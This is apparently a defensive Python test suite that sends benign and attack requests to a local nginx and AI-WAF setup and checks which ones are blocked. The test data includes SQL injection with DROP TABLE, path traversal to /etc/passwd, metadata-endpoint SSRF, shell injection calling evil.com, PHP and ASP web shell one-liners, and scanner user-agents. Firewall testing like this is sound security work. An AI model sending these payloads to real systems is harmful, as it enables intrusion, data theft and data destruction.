#!/usr/bin/env python3
"""Live AI-WAF attack test suite. Runs against http://localhost (nginx → AI-WAF → backend)."""

import sys
import time
import urllib.request
import urllib.parse
import urllib.error
import json

# Nginx ForwardAuth endpoint (URI + headers only — nginx strips body on auth_request)
TARGET_NGINX = "http://localhost"
# AI-WAF direct endpoint (full inspection including body)
TARGET_WAF = "http://127.0.0.1:9999"
# Default: nginx for GET tests, WAF direct for POST body tests
TARGET = TARGET_NGINX
PASS = "\033[92m✓\033[0m"
FAIL = "\033[91m✗\033[0m"
WARN = "\033[93m~\033[0m"

results = []

def req(method, path, body=None, content_type="application/json", headers=None, target=None):
    base = target or TARGET
    # Re-encode query params only when path is not already percent-encoded
    if "?" in path and "%" not in path:
        path_part, qs = path.split("?", 1)
        params = urllib.parse.parse_qsl(qs, keep_blank_values=True)
        qs_encoded = urllib.parse.urlencode(params)
        path = f"{path_part}?{qs_encoded}"
    url = base + path
    data = json.dumps(body).encode() if body else None
    h = {"User-Agent": "Mozilla/5.0 (WAF-Test/1.0)", "Content-Type": content_type}
    if headers:
        h.update(headers)
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=5) as resp:
            return resp.status, resp.read(512)
    except urllib.error.HTTPError as e:
        return e.code, e.read(512)

def test(name, method, path, body=None, expect_blocked=True, content_type="application/json", headers=None, target=None):
    status, _ = req(method, path, body, content_type, headers, target=target)
    blocked = status == 403
    if expect_blocked:
        ok = blocked
        icon = PASS if ok else FAIL
        label = "BLOCKED" if blocked else f"PASSED (got {status})"
    else:
        ok = not blocked
        icon = PASS if ok else FAIL
        label = f"ALLOWED ({status})" if not blocked else "WRONGLY BLOCKED (403)"
    results.append((name, ok))
    print(f"  {icon} [{label:30s}] {name}")
    time.sleep(0.05)

print("\n=== AI-WAF Live Test Suite ===\n")

# ── Baseline (should all be ALLOWED) ──────────────────────────────────────────
print("── Baseline (expect: allowed) ──")
test("Homepage",                   "GET",  "/",                   expect_blocked=False)
test("Normal search",              "GET",  "/search?q=hello",     expect_blocked=False)
test("User profile",               "GET",  "/user/1",             expect_blocked=False)
test("API GET",                    "GET",  "/api/data",           expect_blocked=False)
test("API POST clean",             "POST", "/api/submit",         body={"name": "alice"}, expect_blocked=False)

# ── SQL Injection ──────────────────────────────────────────────────────────────
print("\n── SQL Injection (expect: blocked) ──")
print("   (GET via nginx, POST direct to WAF — nginx ForwardAuth strips bodies)")
test("SQLi classic OR 1=1",        "GET",  "/search?q=' OR 1=1--")
test("SQLi UNION SELECT",          "GET",  "/search?q=1 UNION SELECT username,password FROM users--")
test("SQLi stacked query",         "GET",  "/search?q=1%3B%20DROP%20TABLE%20users--")
test("SQLi in POST body",          "POST", "/api/submit", body={"query": "' OR '1'='1"},           target=TARGET_WAF)

# ── LFI / Path Traversal ───────────────────────────────────────────────────────
print("\n── LFI / Path Traversal (expect: blocked) ──")
test("LFI /etc/passwd",            "GET",  "/search?q=../../../../etc/passwd")
test("LFI encoded",                "GET",  "/search?q=%2e%2e%2f%2e%2e%2fetc%2fpasswd")
test("LFI double encoded",         "GET",  "/search?q=%252e%252e%252fetc%252fpasswd")

# ── SSRF ──────────────────────────────────────────────────────────────────────
print("\n── SSRF (expect: blocked) ──")
test("SSRF internal metadata",     "GET",  "/search?q=http://169.254.169.254/latest/meta-data")
test("SSRF localhost",             "GET",  "/search?q=http://127.0.0.1:22")
test("SSRF file scheme",           "GET",  "/search?q=file:///etc/passwd")

# ── Command Injection / Shell ──────────────────────────────────────────────────
print("\n── Command Injection (expect: blocked) ──")
test("Shell pipe injection",       "GET",  "/search?q=hello|cat /etc/passwd")
test("Shell backtick in URL",      "GET",  "/search?q=`whoami`")
test("PowerShell in body",         "POST", "/api/submit", body={"cmd": "powershell -enc aQBlAHgA"},  target=TARGET_WAF)
test("Unix shell in body",         "POST", "/api/submit", body={"input": "$(curl http://evil.com)"}, target=TARGET_WAF)

# ── Web Shell Upload Patterns ──────────────────────────────────────────────────
print("\n── Web Shell Patterns (expect: blocked) ──")
test("PHP web shell in body",      "POST", "/api/submit", body={"file": "<?php system($_GET['cmd']); ?>"},  target=TARGET_WAF)
test("ASP shell pattern",          "POST", "/api/submit", body={"content": "<%eval request(\"cmd\")%>"},    target=TARGET_WAF)

# ── Scanner / Bad User-Agents ──────────────────────────────────────────────────
print("\n── Scanner User-Agents (expect: blocked) ──")
test("sqlmap UA",                  "GET",  "/",           headers={"User-Agent": "sqlmap/1.7"})
test("Nikto UA",                   "GET",  "/",           headers={"User-Agent": "Nikto/2.1.6"})
test("masscan UA",                 "GET",  "/",           headers={"User-Agent": "masscan/1.0"})

# ── Missing User-Agent ─────────────────────────────────────────────────────────
print("\n── Missing User-Agent (expect: blocked) ──")
test("No User-Agent",              "GET",  "/",           headers={"User-Agent": ""})

# ── Restricted Files ──────────────────────────────────────────────────────────
print("\n── Restricted File Access (expect: blocked) ──")
test(".env file access",           "GET",  "/.env")
test(".git config access",         "GET",  "/.git/config")
test("wp-config.php",              "GET",  "/wp-config.php")

# ── Summary ───────────────────────────────────────────────────────────────────
total = len(results)
passed = sum(1 for _, ok in results if ok)
failed = total - passed

print(f"\n{'='*45}")
print(f"  Results: {passed}/{total} passed", end="")
if failed:
    print(f"  ({failed} unexpected)")
    print("\n  Failed tests:")
    for name, ok in results:
        if not ok:
            print(f"    {FAIL} {name}")
else:
    print("  — all as expected ✓")
print(f"{'='*45}\n")

sys.exit(0 if failed == 0 else 1)
